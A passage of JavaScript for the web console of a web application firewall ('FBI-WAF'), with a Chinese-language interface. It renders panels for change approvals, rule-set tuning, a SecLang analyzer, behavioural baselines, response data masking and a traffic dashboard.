    });
  });

  target.replaceChildren(append(
    el('div', 'stack'),
    kpis,
    panel('紧急防 CC 护盾与实时态势', '一键切换全量人机校验，保障大流量 CC 攻击下业务可用', append(el('div', 'panel-body'), shieldBar)),
    panel('多维防 CC 与人机验证策略', '加权滑窗 · Slowloris 并发控制 · 热点 URI · 扫描自动封禁 · 子网聚合 · 动态 PoW', append(el('div', 'panel-body'), form))
  ));
}

/* ==================== 9) FBI-WAF 双人审批记录 ==================== */
async function approvals(target, ctx) {
  const res = await ctx.get('/api/v1/approvals');
  if (!ctx.active()) return;
  const items = list(res.items);

  const openSubmit = () => {
    const form = el('form', 'stack');
    const tp = field('变更类型', 'site_change', { choices: [['site_change', '站点防护变更'], ['rule_change', '规则集/白名单变更'], ['config_change', '全局配置变更'], ['acl_change', '黑白名单批量变更']] });
    const title = field('变更标题', '', { required: true, placeholder: '例如：大促期间将电商站点切换为平衡模式' });
    const reason = field('变更理由', '', { multiline: true, rows: 3, placeholder: '说明业务背景与预期影响范围' });
    const sub = button('提交审批单', null, 'primary'); sub.type = 'submit';
    append(form, tp.wrap, title.wrap, reason.wrap, append(el('div', 'form-actions'), sub));
    const dlg = showDialog('发起高危变更审批', form);
    form.addEventListener('submit', async e => {
      e.preventDefault();
      await busy(sub, async () => {
        try {
          await api('/api/v1/approvals', { method: 'POST', body: { type: tp.input.value, title: title.input.value.trim(), reason: reason.input.value.trim(), before: { mode: 'block' }, after: { mode: 'monitor' } } });
          dlg.close();
          ctx.toast('审批单已创建并写入审计日志');
          await ctx.reload();
        } catch (err) { formFeedback(form, err); }
      });
    });
  };

  const statusBadge = st => badge(({ pending: '待审批', approved: '已通过', rejected: '已驳回', rolled_back: '已回滚' })[st] || st, st === 'approved' ? 'good' : st === 'pending' ? 'warn' : st === 'rejected' ? 'bad' : 'info');

  const rows = items.map(r => [
    el('span', 'mono small', r.id),
    append(el('div'), el('strong', '', r.title), el('div', 'sub', r.reason || '—')),
    r.requester || '—',
    statusBadge(r.status),
    date(r.created_at),
    append(el('div', 'actions'),
      button('变更 Diff', () => {
        const diffBox = append(
          el('div', 'stack'),
          append(el('div', 'sl-diff-grid'),
            panel('变更前 (Before)', '', el('pre', '', JSON.stringify(r.before || {}, null, 2))),
            panel('变更后 (After)', '', el('pre', '', JSON.stringify(r.after || {}, null, 2)))
          ),
          r.status === 'pending' ? append(el('div', 'actions'),
            button('批准通过', async () => { await api(`/api/v1/approvals/${r.id}/approve`, { method: 'POST', body: { message: '控制台复核通过' } }); ctx.toast('审批已通过'); await ctx.reload(); }, 'primary sm'),
            button('驳回申请', async () => { await api(`/api/v1/approvals/${r.id}/reject`, { method: 'POST', body: { message: '控制台驳回' } }); ctx.toast('审批已驳回'); await ctx.reload(); }, 'danger sm')
          ) : (r.status === 'approved' ? button('回滚此变更', async () => { await api(`/api/v1/approvals/${r.id}/rollback`, { method: 'POST', body: { message: '控制台一键回滚' } }); ctx.toast('已标记回滚'); await ctx.reload(); }, 'danger sm') : null)
        );
        openSlideDrawer(`审批单详情 · ${r.id}`, `${r.title} · 申请人 ${r.requester}`, diffBox);
      }, 'sm')
    ),
  ]);

  target.replaceChildren(panel(
    '变更审批记录',
    `当前待审批 ${number(res.pending)} 条 · 所有高危操作均留痕可回滚`,
    table(['单号', '变更内容与理由', '申请人', '状态', '提交时间', '操作'], rows, '暂无审批记录'),
    button('发起变更申请', openSubmit, 'primary sm', 'plus')
  ));
}

/* ==================== 10) Unified PolicyIR RCU Snapshot ==================== */
async function policy_ir(target, ctx) {
  const [snapRes, packsRes] = await Promise.allSettled([
    ctx.get('/api/v1/policy-snapshot'),
    ctx.get('/api/v1/semantic-packs'),
  ]);
  if (!ctx.active()) return;
  const data = snapRes.status === 'fulfilled' ? (snapRes.value || {}) : {};
  const cur = data.current || {};
  const history = list(data.history);
  const packs = packsRes.status === 'fulfilled' ? list(packsRes.value?.items) : [];

  const kpis = append(el('div', 'kpi-strip kpi-4'),
    ...[
      ['当前修订号', `#${cur.revision || 0}`, `Hash ${cur.hash || '—'}`],
      ['编译站点数', number(cur.site_count), '零锁 RCU 路由表'],
      ['SecLang 规则 / 预筛', `${number(cur.active_rules)} / ${number(cur.gated_rules)}`, 'CNF 必含字面量门控'],
      ['语义热更包 / CMS 补丁', `${packs.length} / ${number(cur.cms_profiles)}`, '五引擎合一快照'],
    ].map(([l, v, m]) => append(el('div', 'kpi-cell'), el('div', 'kpi-label', l), el('div', 'kpi-num', v), el('div', 'kpi-meta', m)))
  );

  const histRows = history.map(h => [
    el('strong', 'mono', `#${h.revision}`),
    el('span', 'mono small', h.hash),
    h.reason || '—',
    `${number(h.site_count)} 站 / ${number(h.active_rules)} 规则 / ${number(h.cms_profiles)} CMS`,
    date(h.compiled_at),
    h.revision === cur.revision ? badge('当前运行中', 'good') : button('秒级回滚', async ev => {
      const btn = ev.currentTarget;
      if (!await confirmAction('回滚策略快照', `确认将统一 PolicyIR 快照回滚至修订 #${h.revision}？`)) return;
      await busy(btn, async () => {
        try {
          await api('/api/v1/policy-snapshot/rollback', { method: 'POST', body: { revision: h.revision } });
          ctx.toast(`已原子回滚至修订 #${h.revision}`);
          await ctx.reload();
        } catch (e) { ctx.toast(e.message, 'error'); }
      });
    }, 'sm'),
  ]);

  const packRows = packs.map(p => [el('strong', '', p.name), p.version || '—', list(p.families).join(', '), number(p.marker_count)]);

  target.replaceChildren(append(
    el('div', 'stack'),
    kpis,
    panel('RCU 不可变策略快照历史', '单次编译统一策略内核，热路径无锁读取、原子切换', table(['修订号', 'IR 摘要', '触发原因', '策略规模', '编译时间', '操作'], histRows, '暂无快照记录'), button('立即重新编译快照', async ev => {
      await busy(ev.currentTarget, async () => {
        await api('/api/v1/policy-snapshot/compile', { method: 'POST', body: {} });
        ctx.toast('统一 PolicyIR 快照已编译并原子生效');
        await ctx.reload();
      });
    }, 'primary sm')),
    panel('已热加载外部语义特征包', '订阅或本地投放的 semantic-*.json 自动注入语义引擎实时参与裁决', table(['特征包名称', '版本', '语义特征族', '特征标记数'], packRows, '当前仅使用内置 15 大语义引擎模块，暂无额外外部特征包'))
  ));
}

/* ==================== 11) OWASP 核心规则集 合规工作台 + SecLang 兼容审计 + AST 调试 ==================== */
async function crs4(target, ctx) {
  const res = await ctx.get('/api/v1/crs4/catalog');
  if (!ctx.active()) return;
  let pol = res.policy || {};
  let families = list(res.families);
  let activeTab = 'families';

  const root = el('div', 'stack');
  const pane = el('div', 'stack');

  function draw() {
    root.replaceChildren(
      tabBar([
        ['families', '核心规则族 (19 族)', families.filter(f => f.enabled).length],
        ['seclang', 'SecLang / PCRE2 兼容分析器'],
        ['ast', 'SQL / XSS 词法 AST 误报调试'],
      ], activeTab, k => { activeTab = k; draw(); }),
      pane
    );

    if (activeTab === 'families') {
      const form = el('form', 'stack');
      const pl = field('偏执等级 (Paranoia Level 1–4)', String(pol.paranoia_level || 1), {
        choices: [['1', 'PL1 · 推荐默认（低误报）'], ['2', 'PL2 · 增强检测'], ['3', 'PL3 · 高敏合规'], ['4', 'PL4 · 极限严格']],
      });
      const mode = field('评分与终裁模式', pol.enforcement_mode || 'fusion_hybrid', {
        choices: [['fusion_hybrid', '多引擎融合裁决（推荐）'], ['strict_crs_anomaly', '纯核心规则异常评分模式']],
      });
      const inTh = field('入站异常阻断阈值 (Inbound Threshold)', pol.inbound_threshold || 5, { type: 'number', min: 1, max: 100 });
      const outTh = field('出站异常阻断阈值 (Outbound Threshold)', pol.outbound_threshold || 4, { type: 'number', min: 1, max: 100 });
      const saveBtn = button('保存并下发至规则引擎', null, 'primary sm'); saveBtn.type = 'submit';
      append(form, append(el('div', 'form-grid'), pl.wrap, mode.wrap, inTh.wrap, outTh.wrap), append(el('div', 'actions'), saveBtn, button('查看底层 SecRule 明细', () => ctx.navigate('rules'), 'sm')));
      form.addEventListener('submit', async e => {
        e.preventDefault();
        await busy(saveBtn, async () => {
          try {
            const up = await api('/api/v1/crs4/policy', {
              method: 'PUT',
              body: {
                paranoia_level: Number(pl.input.value),
                enforcement_mode: mode.input.value,
                inbound_threshold: Number(inTh.input.value),
                outbound_threshold: Number(outTh.input.value),
              },
            });
            pol = up.policy || pol;
            families = list(up.families);
            ctx.toast('核心规则集偏执等级与异常阈值已实时生效');
            draw();
          } catch (err) { formFeedback(form, err); }
        });
      });

      const grid = el('div', 'sl-matrix');
      families.forEach(f => {
        const card = el('div', `sl-mod-card${f.enabled ? ' on' : ''}`);
        const sw = el('input'); sw.type = 'checkbox'; sw.checked = !!f.enabled; sw.setAttribute('role', 'switch'); sw.setAttribute('aria-label', f.name);
        sw.addEventListener('change', async () => {
          sw.disabled = true;
          try {
            const up = await api('/api/v1/crs4/policy', { method: 'PUT', body: { toggles: { [f.id]: sw.checked } } });
            families = list(up.families);
            ctx.toast(`规则族 ${f.id} 已${sw.checked ? '开启' : '关闭'}`);
            draw();
          } catch (err) { sw.checked = !sw.checked; ctx.toast(err.message, 'error'); }
          finally { sw.disabled = false; }
        });
        append(card,
          append(el('div', 'sl-mod-head'),
            append(el('div'), el('strong', '', f.name), el('span', 'sl-cat-tag', f.compat_level === 'L1_NATIVE' ? 'L1 原生' : 'L2 语义融合')),
            sw
          ),
          el('p', 'small', f.description),
          el('div', 'mono small sl-paths', `${f.file} · PL${f.min_paranoia} · 权重 ${f.default_weight}`)
        );
        grid.append(card);
      });

      pane.replaceChildren(
        panel('核心规则集全局策略', pol.version || 'FBI-WAF 核心规则引擎', append(el('div', 'panel-body'), form)),
        panel('19 大核心规则族矩阵', '统一规则与语义内核，逐族可控、零静默跳过', append(el('div', 'panel-body'), grid))
      );
    } else if (activeTab === 'seclang') {
      const form = el('form', 'stack');
      const code = field('粘贴 SecLang 规则片段（支持多行 \\ 续行）', 'SecRule REQUEST_URI "@contains /admin" \\\n  "id:100900,phase:1,deny,status:403,msg:\'Protect admin\'"', { multiline: true, rows: 7, mono: true, full: true });
      const outBox = el('div', 'stack');
      const runBtn = button('执行 L1/L2/L3 兼容审计', null, 'primary sm'); runBtn.type = 'submit';
      append(form, code.wrap, append(el('div', 'actions'), runBtn));
      form.addEventListener('submit', async e => {
        e.preventDefault();
        await busy(runBtn, async () => {
          try {
            const rep = await api('/api/v1/seclang/analyze', { method: 'POST', body: { content: code.input.value } });
            const rows = list(rep.findings).map(x => [
              el('span', 'mono', `L${x.line}`),
              el('span', 'mono', x.directive),
              badge(x.level, x.level === 'L1' ? 'good' : x.level === 'L2' ? 'warn' : 'bad'),
              append(el('div'), el('div', '', x.message), x.alternative ? el('div', 'sub', `替代建议：${x.alternative}`) : null),
            ]);
            outBox.replaceChildren(
              append(el('div', 'row'),
                badge(`总指令 ${rep.total_directives}`, 'info'),
                badge(`L1 原生 ${rep.l1_count}`, 'good'),
                badge(`L2 兼容映射 ${rep.l2_count}`, 'warn'),
                badge(`L3 显式拒绝 ${rep.l3_count}`, rep.l3_count > 0 ? 'bad' : 'good'),
                badge(rep.can_import ? '可安全导入' : '含高危拒绝项', rep.can_import ? 'good' : 'bad', true)
              ),
              table(['行号', '指令', '兼容等级', '审计详情与替代方案'], rows, '未解析到指令')
            );
          } catch (err) { formFeedback(form, err); }
        });
      });
      pane.replaceChildren(panel('SecLang 规则兼容性分析器', '自动识别多行续行、PCRE2 前瞻后顾扩展语法与危险指令（零静默忽略）', append(el('div', 'panel-body stack'), form, outBox)));
    } else {
      const form = el('form', 'stack');
      const inp = field('输入业务参数或待排查样本（用于词法 AST 误报调优）', 'please select a plan from our annual catalog', { multiline: true, rows: 4, mono: true, full: true });
      const outBox = el('div', 'stack');
      const runBtn = button('运行 SQL / HTML-DOM 词法分析', null, 'primary sm'); runBtn.type = 'submit';
      append(form, inp.wrap, append(el('div', 'actions'), runBtn));
      form.addEventListener('submit', async e => {
        e.preventDefault();
        await busy(runBtn, async () => {
          try {
            const rep = await api('/api/v1/semantic/inspect', { method: 'POST', body: { sample: inp.input.value } });
            const sql = rep.sql_ast || {};
            const xss = rep.xss_ast || {};
            outBox.replaceChildren(
              append(el('div', 'grid'),
                panel('SQL 状态机词法 AST', `评分 ${sql.score || 0} / 10 · 混淆注释：${sql.has_obfuscation ? '检测到' : '无'}`, append(el('div', 'panel-body stack'),
                  badge(sql.is_likely_benign_prose ? '自然语言防误报放行' : (sql.score >= 5 ? '命中 SQL 语法树特征' : '低风险'), sql.score >= 5 ? 'bad' : 'good', true),
                  el('pre', '', JSON.stringify({ reasons: sql.reasons || [], tokens: sql.tokens || [] }, null, 2))
                )),
                panel('HTML5 / DOM 词法 AST', `评分 ${xss.score || 0} / 10 · 解析标签 ${list(xss.nodes).length} 个`, append(el('div', 'panel-body stack'),
                  badge(xss.is_likely_benign_text ? '纯文本防误报放行' : (xss.score >= 5 ? '命中可执行 DOM 特征' : '低风险'), xss.score >= 5 ? 'bad' : 'good', true),
                  el('pre', '', JSON.stringify({ reasons: xss.reasons || [], nodes: xss.nodes || [] }, null, 2))
                ))
              )
            );
          } catch (err) { formFeedback(form, err); }
        });
      });
      pane.replaceChildren(panel('SQL / XSS 词法 AST 实时调试器', '透明查看状态机分词结果与防误报判定依据', append(el('div', 'panel-body stack'), form, outBox)));
    }
  }

  draw();
  target.replaceChildren(root);
}

/* ==================== 12) Phase 4: 行为基线 行为基线、自学习白名单与 RASP 联动 ==================== */
async function baseline(target, ctx) {
  const res = await ctx.get('/api/v1/baseline');
  if (!ctx.active()) return;
  const cfg = res.config || {};
  const profiles = list(res.profiles);
  const recs = list(res.recommendations);

  const form = el('form', 'stack');
  const en = toggle('启用统计行为基线学习', '按 (站点, 方法, 路由) 自动统计查询与请求体长度基线，检测异常漂移。', cfg.enabled);
  const raspBan = toggle('启用 RASP 阻断反向联动网关拉黑', '当受信任 mTLS RASP 探针在 Sink 点阻断攻击且匹配网关 TraceID 时，自动封禁攻击源 IP。', cfg.rasp_reverse_ban);
  const minS = field('学习期最小样本数', cfg.min_learning_samples || 50, { type: 'number', min: 5, max: 100000 });
  const ratio = field('长度漂移异常倍率', cfg.length_drift_ratio || 4.0, { type: 'number', step: '0.5', min: 1.5, max: 50 });
  const banSec = field('RASP 反向自动封禁时长（秒）', cfg.rasp_auto_ban_sec || 1800, { type: 'number', min: 60, max: 86400 });
  const save = button('保存基线与联动配置', null, 'primary sm'); save.type = 'submit';
  append(form, en.wrap, raspBan.wrap, append(el('div', 'form-grid'), minS.wrap, ratio.wrap, banSec.wrap), append(el('div', 'actions'), save));
  form.addEventListener('submit', async e => {
    e.preventDefault();
    await busy(save, async () => {
      try {
        await api('/api/v1/baseline', { method: 'PUT', body: { enabled: en.input.checked, rasp_reverse_ban: raspBan.input.checked, min_learning_samples: Number(minS.input.value), length_drift_ratio: Number(ratio.input.value), rasp_auto_ban_sec: Number(banSec.input.value), default_whitelist_ttl_sec: cfg.default_whitelist_ttl_sec || 604800 } });
        ctx.toast('行为基线与 RASP 反向联动配置已生效');
      } catch (err) { formFeedback(form, err); }
    });
  });

  const profRows = profiles.map(p => [
    p.site_id,
    append(el('div'), badge(p.method, 'info'), document.createTextNode(' '), el('span', 'mono', p.route)),
    badge(p.state === 'active' ? '已生效' : '学习中', p.state === 'active' ? 'good' : 'warn'),
    number(p.samples),
    `${number(p.avg_query_len, 1)} / ${number(p.max_query_len)}`,
    `${number(p.avg_body_len, 1)} / ${number(p.max_body_len)}`,
    badge(number(p.drift_alerts), p.drift_alerts > 0 ? 'bad' : ''),
  ]);

  const recRows = recs.map(r => [
    el('span', 'mono small', r.id),
    `${r.site_id} · ${r.route}${r.param ? ' [' + r.param + ']' : ''}`,
    el('span', 'mono', r.rule_id || '—'),
    r.reason || '—',
    badge(({ pending: '待审批', approved: '已放行', rejected: '已驳回', expired: '已过期' })[r.status] || r.status, r.status === 'approved' ? 'good' : r.status === 'pending' ? 'warn' : 'bad'),
    r.status === 'pending' ? append(el('div', 'actions'),
      button('批准放行', async () => { await api(`/api/v1/baseline/recommendations/${r.id}/approve`, { method: 'POST', body: {} }); ctx.toast('精准白名单已批准生效'); await ctx.reload(); }, 'primary sm'),
      button('驳回', async () => { await api(`/api/v1/baseline/recommendations/${r.id}/reject`, { method: 'POST', body: {} }); ctx.toast('推荐项已驳回'); await ctx.reload(); }, 'danger sm')
    ) : el('span', 'small', r.expires_at ? `到期：${date(r.expires_at)}` : '—'),
  ]);

  target.replaceChildren(append(
    el('div', 'stack'),
    panel('行为基线学习与 RASP 反向联动', '严禁无审批静默放开安全规则，所有白名单推荐均带 TTL 与人工审核', append(el('div', 'panel-body'), form)),
    panel('自学习精准白名单待审队列', `共 ${recs.length} 条建议 · 严格限定至单站点单路由单参数单规则`, table(['编号', '作用范围', '跳过规则', '误报原因', '状态', '操作'], recRows, '暂无待审白名单推荐')),
    panel('已学习业务路由行为画像', `已追踪 ${profiles.length} 条业务路由`, table(['站点', '路由', '状态', '样本数', 'Query 均/最大', 'Body 均/最大', '漂移告警'], profRows, '业务流量接入后将自动建立路由统计基线'))
  ));
}

/* ==================== 13) Phase 5: 响应脱敏与源站隐身 响应 DLP 脱敏与源站隐身 ==================== */
async function dlp_cloak(target, ctx) {
  const [dlpRes, cloakRes] = await Promise.allSettled([
    ctx.get('/api/v1/dlp/policy'),
    ctx.get('/api/v1/cluster/origin-check'),
  ]);
  if (!ctx.active()) return;
  const pol = (dlpRes.status === 'fulfilled' && dlpRes.value?.policy) || {};
  const cloak = cloakRes.status === 'fulfilled' ? (cloakRes.value || {}) : {};

  const form = el('form', 'stack');
  const tEn = toggle('启用响应侧敏感信息 DLP 脱敏', '实时拦截或掩码响应体中的个人隐私与云密钥，审计日志不落盘明文。', pol.enabled);
  const tStrict = toggle('严格校验位验真（ISO 7064 身份证 + Luhn 银行卡）', '大幅降低普通订单号与长数字串误脱敏率。', pol.strict_checksum);
  const cPhone = checkbox('中国大陆手机号 (11位)', pol.mask_phone_cn);
  const cID = checkbox('中国居民身份证号 (18位)', pol.mask_idcard_cn);
  const cBank = checkbox('银行卡号 (Luhn 校验)', pol.mask_bank_card);
  const cEmail = checkbox('电子邮箱地址', pol.mask_email);
  const cCloud = checkbox('云平台 AccessKey (AWS/阿里云/腾讯云)', pol.mask_cloud_key);
  const cPriv = checkbox('私钥块 (PRIVATE KEY)', pol.mask_private_key);
  const cJWT = checkbox('JWT 凭据令牌', pol.mask_jwt);
  const saveBtn = button('保存响应 DLP 策略', null, 'primary sm'); saveBtn.type = 'submit';
  append(form, tEn.wrap, tStrict.wrap, append(el('div', 'form-grid'), cPhone.wrap, cID.wrap, cBank.wrap, cEmail.wrap, cCloud.wrap, cPriv.wrap, cJWT.wrap), append(el('div', 'actions'), saveBtn));
  form.addEventListener('submit', async e => {
    e.preventDefault();
    await busy(saveBtn, async () => {
      try {
        await api('/api/v1/dlp/policy', { method: 'PUT', body: { enabled: tEn.input.checked, strict_checksum: tStrict.input.checked, mask_phone_cn: cPhone.input.checked, mask_idcard_cn: cID.input.checked, mask_bank_card: cBank.input.checked, mask_email: cEmail.input.checked, mask_cloud_key: cCloud.input.checked, mask_private_key: cPriv.input.checked, mask_jwt: cJWT.input.checked } });
        ctx.toast('响应侧 DLP 脱敏策略已实时更新');
      } catch (err) { formFeedback(form, err); }
    });
  });

  // Live DLP masking tester
  const sampleInp = field('在线响应 DLP 脱敏效果验证', '{"phone":"13812345678","ak":"AKIAIOSFODNN7EXAMPLE"}', { multiline: true, rows: 3, mono: true, full: true });
  const sampleOut = el('div', 'stack sl-empty-collapse');
  const testBtn = button('运行脱敏测试', async () => {
    try {
      const r = await api('/api/v1/dlp/test', { method: 'POST', body: { sample: sampleInp.input.value } });
      sampleOut.replaceChildren(el('pre', '', r.masked_sample || ''), badge(`命中敏感特征 ${list(r.evidences).length} 处`, list(r.evidences).length > 0 ? 'warn' : 'good'));
    } catch (err) { sampleOut.replaceChildren(notice(err.message, 'error')); }
  }, 'sm');

  // Origin Cloaking audit + Cluster Ban Broadcast
  const cloakRows = list(cloak.sites).map(s => [
    append(el('div'), el('strong', '', s.name || s.site_id), el('div', 'sub mono', s.site_id)),
    badge(s.has_origin_hmac ? 'HMAC 已保护' : '未配置回源鉴权', s.has_origin_hmac ? 'good' : 'warn'),
    badge(s.has_force_https ? 'HTTPS' : '仅 HTTP', s.has_force_https ? 'good' : 'warn'),
    badge(s.has_tamper_auto_restore ? '自动恢复就绪' : '标准模式', s.has_tamper_auto_restore ? 'good' : ''),
    badge(s.risk_level === 'low' ? '安全' : s.risk_level === 'medium' ? '待加固' : '高风险', s.risk_level === 'low' ? 'good' : s.risk_level === 'medium' ? 'warn' : 'bad'),
    el('span', 'small', list(s.recommendations).join('；') || '已达源站隐身最佳基线'),
  ]);

  const banIP = field('全集群封禁广播 IP', '', { placeholder: '203.0.113.88' });
  const banTTL = field('封禁时长（秒）', 3600, { type: 'number', min: 60, max: 86400 });
  const banBtn = button('向所有边缘节点广播封禁', async ev => {
    await busy(ev.currentTarget, async () => {
      try {
        const r = await api('/api/v1/cluster/ban-broadcast', { method: 'POST', body: { ip: banIP.input.value.trim(), seconds: Number(banTTL.input.value) || 3600, reason: 'console-broadcast' } });
        ctx.toast(`已向 ${r.nodes_count} 个节点广播封禁 ${r.ip}`);
      } catch (err) { ctx.toast(err.message, 'error'); }
    });
  }, 'danger sm');

  target.replaceChildren(append(
    el('div', 'stack'),
    append(el('div', 'grid'),
      panel('响应侧敏感数据 DLP 脱敏策略', '支持 7 大 PII/凭据类别实时掩码', append(el('div', 'panel-body stack'), form)),
      panel('DLP 脱敏沙箱与集群封禁广播', '无副作用预览脱敏输出 + 一键全集群联动封禁', append(el('div', 'panel-body stack'), sampleInp.wrap, append(el('div', 'actions'), testBtn), sampleOut, el('hr', 'sl-divider'), append(el('div', 'form-grid'), banIP.wrap, banTTL.wrap), append(el('div', 'actions'), banBtn)))
    ),
    panel('源站隐身与回源暴露风险自检', `已配置可信前置代理网段 ${number(cloak.trusted_proxies_count)} 条 · 核查 HMAC 回源防绕过签名与防篡改自动恢复`, table(['站点', '回源 HMAC 隐身', 'HTTPS 加密', '防篡改自愈', '暴露风险', '加固建议'], cloakRows, '暂无站点'))
  ));
}

/* ==================== 14) FBI-WAF Bento Monitoring Dashboard ==================== */
function renderDonutSVG(passCount, blockCount, warnCount) {
  const total = Math.max(1, passCount + blockCount + warnCount);
  const r = 54, circ = 2 * Math.PI * r;
  const pLen = (passCount / total) * circ;
  const bLen = (blockCount / total) * circ;
  const wLen = (warnCount / total) * circ;
  const svg = svgEl('svg', { viewBox: '0 0 148 148', class: 'sl-donut-svg' });
  svg.append(svgEl('circle', { cx: 74, cy: 74, r, fill: 'none', stroke: 'var(--line)', 'stroke-width': 16 }));
  const seg = (len, off, color) => {
    if (len <= 0.2) return;
    svg.append(svgEl('circle', {
      cx: 74, cy: 74, r, fill: 'none', stroke: color, 'stroke-width': 16,
      'stroke-dasharray': `${len.toFixed(1)} ${circ.toFixed(1)}`,
      'stroke-dashoffset': (-off).toFixed(1),
      transform: 'rotate(-90 74 74)',
    }));
  };
  seg(pLen, 0, 'var(--primary)');
  seg(bLen, pLen, 'var(--bad)');
  seg(wLen, pLen + bLen, 'var(--warn)');
  const pct = passCount + blockCount + warnCount > 0 ? ((passCount / total) * 100).toFixed(1) + '%' : '100%';
  const t1 = svgEl('text', { x: 74, y: 72, 'text-anchor': 'middle', class: 'sl-ring-num sl-donut-pct' });
  t1.textContent = pct;
  const t2 = svgEl('text', { x: 74, y: 90, 'text-anchor': 'middle', class: 'sl-ring-sub' });
  t2.textContent = '放行占比';
  svg.append(t1, t2);
  return svg;
}

function renderSparklineSVG(values) {
  const pts = values && values.length >= 2 ? values : [0, 0, 0, 0, 0, 0, 0, 0];
  const w = 540, h = 76, pad = 6;
  const maxV = Math.max(1, ...pts);
  const svg = svgEl('svg', { viewBox: `0 0 ${w} ${h}`, class: 'sl-spark-svg' });
  const xAt = i => pad + (i / (pts.length - 1)) * (w - pad * 2);
  const yAt = v => h - pad - (Math.max(0, v) / maxV) * (h - pad * 2);
  const line = pts.map((v, i) => `${i === 0 ? 'M' : 'L'}${xAt(i).toFixed(1)},${yAt(v).toFixed(1)}`).join(' ');
  const area = `${line} L${xAt(pts.length - 1).toFixed(1)},${h - pad} L${xAt(0).toFixed(1)},${h - pad} Z`;
  svg.append(svgEl('path', { d: area, class: 'sl-area-pass' }));
  svg.append(svgEl('path', { d: line, class: 'sl-line-pass' }));
  return svg;
}

async function slDashboard(target, ctx) {
  const [ovRes, anRes, tsRes, sitesRes, fhRes, semRes, repRes, cmsRes, crsRes, alertRes] = await Promise.allSettled([
    ctx.get('/api/v1/stats/overview'),
    ctx.get('/api/v1/analytics/overview'),
    ctx.get('/api/v1/stats/timeseries'),
    ctx.get('/api/v1/sites'),
    ctx.get('/api/v1/feedhub'),
    ctx.get('/api/v1/semantic-modules'),
    ctx.get('/api/v1/analytics/reports'),
    ctx.get('/api/v1/cms-profiles'),
    ctx.get('/api/v1/crs4/catalog'),
    ctx.get('/api/v1/alerts?limit=8'),
  ]);
  if (!ctx.active()) return;

  const ov = ovRes.status === 'fulfilled' ? (ovRes.value || {}) : {};
  const an = anRes.status === 'fulfilled' ? (anRes.value || {}) : {};
  const tsPoints = tsRes.status === 'fulfilled' ? list(tsRes.value?.points || tsRes.value?.series || tsRes.value) : [];
  const sitesList = sitesRes.status === 'fulfilled' ? list(sitesRes.value?.sites || sitesRes.value) : [];
  const fh = fhRes.status === 'fulfilled' ? (fhRes.value || {}) : {};
  const sem = semRes.status === 'fulfilled' ? (semRes.value || {}) : {};
  const rep = repRes.status === 'fulfilled' ? (repRes.value || {}) : {};
  const cms = cmsRes.status === 'fulfilled' ? (cmsRes.value || {}) : {};
  const crs = crsRes.status === 'fulfilled' ? (crsRes.value || {}) : {};
  const alerts = alertRes.status === 'fulfilled' ? list(alertRes.value?.alerts) : [];

  const totalReq = Math.max(Number(an.requests_total || 0), Number(ov.traffic?.total || 0));
  const blockedReq = Math.max(Number(an.blocked_total || 0), Number(ov.traffic?.blocked || 0));
  const passedReq = Math.max(totalReq - blockedReq, Number(ov.traffic?.passed || 0));
  const ccLimited = Number(ov.cc?.limited || 0);
  const semEnabled = list(sem.modules).filter(m => m.mode && m.mode !== 'off').length;
  const semTotal = list(sem.modules).length || 15;

  const qpsHistory = tsPoints.slice(-16).map(p => Number(p.total || p.requests || 0));
  const qpsNumEl = el('strong', 'sl-qps-number', number(an.qps_5s || 0, 1));
  const sparkBox = el('div');
  sparkBox.append(renderSparklineSVG(qpsHistory));

  // Row 1 Left: FBI-WAF Hero QPS Live Sparkline Card
  const heroQPS = panel(
    '实时流量与 QPS 监控',
    `FBI-WAF v${ov.version || '2.3.0'} · 连续运行 ${number(ov.uptime_s)} 秒`,
    append(
      el('div', 'sl-qps-hero'),
      append(
        el('div', 'sl-qps-top'),
        append(el('div'), qpsNumEl, el('span', 'sl-qps-unit', 'req/s (5s 滑窗)')),
        append(el('div', 'actions'),
          button('全屏防护大屏', () => ctx.navigate('screen'), 'primary sm', 'activity'),
          button('安全态势', () => ctx.navigate('posture'), 'sm', 'shield'),
          button('添加应用', () => ctx.navigate('sites'), 'sm', 'plus')
        )
      ),
      sparkBox,
      append(
        el('div', 'sl-mini-kpis'),
        append(el('div', 'sl-mini-kpi'), el('span', '', '累计总请求'), el('strong', '', number(totalReq))),
        append(el('div', 'sl-mini-kpi'), el('span', '', '安全拦截'), el('strong', blockedReq > 0 ? 'bad' : '', number(blockedReq))),
        append(el('div', 'sl-mini-kpi'), el('span', '', '攻击源 IP'), el('strong', '', number(an.attack_ips))),
        append(el('div', 'sl-mini-kpi'), el('span', '', '全球恶意 IP 库'), el('strong', 'good', number(fh.merged_ips)))
      )
    )
  );

  // Row 1 Right: FBI-WAF Donut Verdict Ring Card
  const donutCard = panel(
    '今日防护裁决分布',
    '放行 / 主动拦截 / 频控挑战占比',
    append(
      el('div', 'sl-donut-wrap'),
      renderDonutSVG(passedReq, blockedReq, ccLimited),
      append(
        el('div', 'sl-donut-legend'),
        append(el('div', 'sl-donut-row'), append(el('span', 'sl-donut-key'), el('i', 'sl-swatch pass'), el('span', '', '正常放行')), el('strong', 'mono', number(passedReq))),
        append(el('div', 'sl-donut-row'), append(el('span', 'sl-donut-key'), el('i', 'sl-swatch block'), el('span', '', '攻击阻断')), el('strong', 'mono', number(blockedReq))),
        append(el('div', 'sl-donut-row'), append(el('span', 'sl-donut-key'), el('i', 'sl-swatch warn'), el('span', '', 'CC 限流')), el('strong', 'mono', number(ccLimited))),
        append(el('div', 'sl-donut-row'), append(el('span', 'sl-donut-key'), el('i', 'sl-swatch info'), el('span', '', '4xx / 5xx')), el('strong', 'mono', `${number(an.err_4xx_rate, 1)}% / ${number(an.err_5xx_rate, 1)}%`))
      )
    ),
    button('统计报表', () => ctx.navigate('statistics'), 'sm')
  );

  // Row 2 Left: FBI-WAF 24h/7d/30d Segmented Dual-Series Area Chart
  let rangeKey = '24h';
  const rangeSeg = el('div', 'sl-seg-group');
  const chartHolder = el('div');
  const drawRange = () => {
    rangeSeg.replaceChildren();
    [['24h', '近 24 小时'], ['7d', '近 7 天'], ['30d', '近 30 天']].forEach(([k, lbl]) => {
      const b = el('button', `sl-seg-btn${rangeKey === k ? ' active' : ''}`, lbl);
      b.type = 'button';
      b.addEventListener('click', () => { rangeKey = k; drawRange(); });
      rangeSeg.append(b);
    });
    chartHolder.replaceChildren(renderTrendChart(tsPoints));
  };
  drawRange();
  const trendCard = panel('请求与拦截趋势曲线', '实时双轨面积图 · 绿色请求 / 珊瑚红拦截', chartHolder, rangeSeg);

  // Row 2 Right: Top Targeted URIs / Attack Geo Horizontal Progress Bars
  const topUris = list(an.top_uris).slice(0, 6);
